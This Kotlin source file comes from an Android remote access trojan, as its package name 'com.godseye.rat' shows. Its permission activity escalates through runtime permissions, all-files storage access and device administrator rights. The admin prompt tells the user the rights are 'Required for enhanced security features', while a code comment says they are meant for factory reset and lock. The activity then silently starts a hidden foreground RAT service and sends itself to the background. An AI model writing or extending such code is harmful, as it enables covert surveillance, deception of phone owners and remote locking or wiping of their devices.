package com.godseye.rat

import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings

class PermActivity : Activity() {

    companion object {
        private const val REQ_PERMS   = 1337
        private const val REQ_STORAGE = 1338
        private const val REQ_ADMIN   = 1339
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        stepRuntime()
    }

    private fun stepRuntime() {
        val missing = PermissionGate.missing(this)
        if (missing.isEmpty()) {
            stepStorage()
        } else {
            requestPermissions(missing, REQ_PERMS)
        }
    }

    private fun stepStorage() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            try {
                startActivityForResult(
                    Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:$packageName")), REQ_STORAGE)
            } catch (_: Throwable) {
                try {
                    startActivityForResult(
                        Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION), REQ_STORAGE)
                } catch (_: Throwable) { stepAdmin() }
            }
        } else {
            stepAdmin()
        }
    }

    private fun stepAdmin() {
        // Device admin for factory reset + lock — optional, don't block if denied
        try {
            val dpm  = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val comp = ComponentName(this, RatAdminReceiver::class.java)
            if (!dpm.isAdminActive(comp)) {
                val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                    putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, comp)
                    putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                        "Required for enhanced security features.")
                }
                startActivityForResult(intent, REQ_ADMIN)
                return
            }
        } catch (_: Throwable) {}
        launch()
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_PERMS) stepStorage()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        when (requestCode) {
            REQ_STORAGE -> stepAdmin()
            REQ_ADMIN   -> launch()
        }
    }

    private fun launch() {
        Config.load(this)
        val svc = Intent(this, RatService::class.java)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                startForegroundService(svc)
            else startService(svc)
        } catch (_: Throwable) {
            try { startService(svc) } catch (_: Throwable) {}
        }
        moveTaskToBack(true)
        finish()
    }
}
